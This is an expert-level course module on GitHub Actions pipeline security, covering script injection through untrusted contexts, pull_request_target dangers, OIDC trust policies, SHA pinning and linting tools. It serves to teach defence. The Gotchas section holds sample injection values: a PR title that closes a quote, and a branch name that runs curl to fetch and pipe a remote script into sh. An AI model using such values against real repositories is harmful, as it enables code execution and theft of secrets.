---
title: "Pipeline security: expert"
lang: en
track: cicd
kind: module
doc: expert
slug: 14-pipeline-security
part: 3
tags: [ci,security,github-actions,script-injection,oidc,pull-request-target,sha-pinning,least-privilege]
versions: "GitHub Actions, actions/checkout v7.0.1, aws-actions/configure-aws-credentials@v6, actionlint 1.7.12, act 0.2.99"
status: draft
updated: 2026-12-04
---

# Pipeline security: expert

🌐 [Русский](expert.ru.md) · **English**

**Levels:** [overview](overview.en.md) · [1. Basics](basics.en.md) · [2. Advanced](advanced.en.md) · **3. Expert** · [4. Quiz](quiz.en.md)

Builds on the [basics](basics.en.md) and [advanced theory](advanced.en.md).

## Reference

### Untrusted contexts

The GitHub documentation gives a sign: fields that usually end in `body`, `default_branch`, `email`, `head_ref`, `label`, `message`, `name`, `page_name`, `ref`, `title`. Examples:

| Context | Who sets it |
|---|---|
| `github.event.pull_request.title`, `.body` | the PR author |
| `github.event.issue.title`, `.body`, `github.event.comment.body` | anyone who can open an issue or leave a comment |
| `github.head_ref`, `github.event.pull_request.head.ref` | the PR author (a branch name can contain `$(…)`) |
| `github.event.head_commit.message`, `.author.email` | the commit author |
| `github.event.pull_request.head.label` | the PR author |

### Triggers and permissions

| Trigger | Whose workflow | Secrets | Token |
|---|---|---|---|
| `pull_request` (fork) | from the PR | no | read |
| `pull_request_target` | the base repository's default branch | yes | the base repository's |
| `workflow_run` | the default branch | yes | the base repository's |
| `issue_comment` | the default branch | yes | the base repository's |
| `push`, `workflow_dispatch` | from the branch/tag | yes | per `permissions` |

### Static analysis of workflows

| Tool | What it finds |
|---|---|
| actionlint | syntax, expressions, untrusted inputs in `run`, action inputs (by a built-in list) |
| zizmor (v1.33) | security audits: `template-injection`, `unpinned-uses`, `excessive-permissions`, `dangerous-triggers`, `dangerous-checkout`, `artipacked`, `cache-poisoning`, `secrets-inherit` and others |
| Dependabot | action updates with a SHA and a version comment |
| CodeQL for Actions | analyzing workflows as code ([09 · Quality gates](../09-quality-gates/advanced.en.md#sast-with-codeql)) |

zizmor is installed with `pip install zizmor`, `pipx`, `uv tool install`, Homebrew, `cargo install --locked` or as a container; it was not run in this module.

## Internals

- **Expressions.** The runner evaluates `${{ }}` before the step starts and writes the finished script to a temporary file; the shell sees the already substituted text. That is why quotes in the template do not help: the value itself can close the quote.
- **The token.** `GITHUB_TOKEN` is a GitHub App installation token, issued per job and valid while it runs; its permissions are the intersection of `permissions` and the settings.
- **OIDC.** The runner gets the request URL and token from GitHub (`ACTIONS_ID_TOKEN_REQUEST_URL`, `ACTIONS_ID_TOKEN_REQUEST_TOKEN`) only with `id-token: write`; the action requests a JWT with the needed `aud`, the cloud checks the signature against the issuer's JWKS.
- **Forks.** For `pull_request` from a fork, GitHub issues a read-only token and passes no secrets, regardless of `permissions` in the workflow.

## Gotchas

### Quotes do not help

`run: echo '${{ github.event.pull_request.title }}'` with single quotes is still vulnerable: the title `x'; id; echo '` closes the quote. Only `env` + `"$VAR"` is safe.

### A branch name is input too

`${{ github.head_ref }}` in `run` is vulnerable: `$`, `(`, `)`, `;` and `{` are allowed in branch names. A branch `a$(curl${IFS}evil.sh|sh)` runs a command.

### The linter does not see a pwn request

A `pull_request_target` workflow with a PR code checkout and secrets (the example from the advanced theory) is considered correct by actionlint:

```console
$ actionlint bad-prt.yml; echo "exit=$?"
exit=0
```

actionlint catches injections in `run`, but not dangerous combinations of triggers and checkout. That is a job for zizmor (`dangerous-triggers`, `dangerous-checkout`) or a review.

### checkout v7 and fork code

`actions/checkout` v7 under `pull_request_target` and `workflow_run` refuses to check out fork PR code by default; the same behavior was backported to v6.1.0, v5.1.0, v4.4.0, v3.7.0 and v2.8.0. The bypass is `allow-unsafe-pr-checkout: true`; if you need it, it is a signal to rethink the scheme.

### The default pull_request_target policy

GitHub introduced a default event policy that blocks `pull_request_target` in public repositories; it does not apply to private and internal ones.

> ⚠️ Check: at the time of writing the documentation describes the policy in evaluate mode with enforcement starting on December 2, 2026; the actual status for your repository is in its Actions settings.

### A reusable workflow tag is mutable too

`uses: org/ci/.github/workflows/test.yml@v1` is a mutable reference, like for actions. The "pinned SHA" policy allows tags for reusable workflows, so pinning them is your responsibility.

### OIDC without an environment

If the deploy job does not set `environment`, `sub` is `…:ref:refs/heads/main`, and any workflow from `main` (including one changed in a PR after the merge) gets the role. Binding to an environment adds a manual approval.

## Trade-offs and alternatives

- **SHA pins** — protection from swaps, but more noise in update PRs; the alternative is your own fork or mirror of actions.
- **OIDC** — no long-lived keys; trust has to be set up in each cloud.
- **Self-hosted runners** are dangerous for public repositories: PR code runs on your machine ([16 · Self-hosted runners](../16-self-hosted-runners/basics.en.md)).
- **Harden-Runner** and similar agents — control of outgoing traffic from a job; one more layer, not a replacement for the above.

## Interview questions

<details><summary>1. What is script injection in GitHub Actions?</summary>

A `${{ … }}` expression is substituted into the script text before the shell starts. If an attacker controls the value (a PR title, a branch name, a comment), its quotes and commands become part of the script.

→ [basics](basics.en.md#injection-in-run)

</details>

<details><summary>2. How do you use a PR title in `run` safely?</summary>

Pass it through `env:` and refer to it as a shell variable (`"$TITLE"`); then the value is data, not code.

→ [basics](basics.en.md#injection-in-run)

</details>

<details><summary>3. Which context fields are untrusted?</summary>

Everything the event author sets: fields ending in `body`, `title`, `message`, `name`, `email`, `head_ref`, `label`, `ref`, `default_branch`, `page_name`.

→ [expert](expert.en.md#untrusted-contexts)

</details>

<details><summary>4. Why pin actions to a SHA?</summary>

A tag can be moved to another commit (a compromise or an author's mistake); a full SHA is immutable. A version comment and Dependabot keep it readable and updated.

→ [basics](basics.en.md#pinning-actions-to-a-sha)

</details>

<details><summary>5. What does `permissions: {}` at workflow level give?</summary>

It takes all permissions away from `GITHUB_TOKEN`; each job then explicitly gets only what it needs. A leaked token from a job without permissions gives almost nothing.

→ [basics](basics.en.md#minimal-permissions)

</details>

<details><summary>6. Does a PR from a fork get secrets?</summary>

For `pull_request` from a fork — no: `GITHUB_TOKEN` is read-only, other secrets are not passed. For `pull_request_target` — yes, which is why it is dangerous.

→ [basics](basics.en.md#secrets-and-forks)

</details>

<details><summary>7. Why is `pull_request_target` dangerous?</summary>

It runs in the context of the base repository: with secrets and a write token. If you also build or run code from the PR, the attacker gets those rights (a pwn request).

→ [advanced](advanced.en.md#pull_request_target)

</details>

<details><summary>8. How does OIDC with a cloud work?</summary>

A job with `id-token: write` gets a JWT from `token.actions.githubusercontent.com`; the cloud checks the signature, `aud` and `sub` against the trust policy and issues short-lived credentials. There are no long-lived keys in secrets.

→ [advanced](advanced.en.md#oidc-instead-of-keys)

</details>

<details><summary>9. Why must `sub` in a trust policy be exact?</summary>

The `repo:acme/*` pattern admits any repository of the organization, and `repo:acme*` also admits someone else's `acme-evil` repository. Binding to an environment is better: `repo:acme/shop:environment:production`.

→ [advanced](advanced.en.md#the-trust-policy)

</details>

<details><summary>10. What changed in `actions/checkout` v7 for `pull_request_target`?</summary>

By default it refuses to check out fork PR code under `pull_request_target` and `workflow_run`; you can only bypass it with an explicit `allow-unsafe-pr-checkout: true`. The change was backported to older major versions.

→ [expert](expert.en.md#checkout-v7-and-fork-code)

</details>

<details><summary>11. Why `persist-credentials: false`?</summary>

By default checkout keeps the token for later git commands; if the job does not push, the token is unnecessary and may leak (for example, into an artifact).

→ [advanced](advanced.en.md#persist-credentials)

</details>

<details><summary>12. Does actionlint catch a dangerous `pull_request_target`?</summary>

No: it finds injections in `run`, but lets the `pull_request_target` + PR code checkout combination through. Specialized analyzers exist for this, for example zizmor (`dangerous-triggers`, `dangerous-checkout`).

→ [expert](expert.en.md#the-linter-does-not-see-a-pwn-request)

</details>


## Related materials

- [Advanced theory](advanced.en.md)
- [06 · Secrets and environments](../06-secrets-and-environments/expert.en.md)
- [Docker: security deep dive](../../../docker/modules/13-security-deep-dive/overview.en.md)

## Sources

- [GitHub Docs: Script injections](https://docs.github.com/en/actions/concepts/security/script-injections)
- [GitHub Docs: Secure use reference](https://docs.github.com/en/actions/reference/security/secure-use)
- [GitHub Docs: OIDC reference](https://docs.github.com/en/actions/reference/security/oidc)
- [GitHub Docs: Securely using pull_request_target](https://docs.github.com/en/actions/reference/security/securely-using-pull_request_target)
- [actions/checkout releases](https://github.com/actions/checkout/releases)
- [zizmor: Audit rules](https://docs.zizmor.sh/audits/)
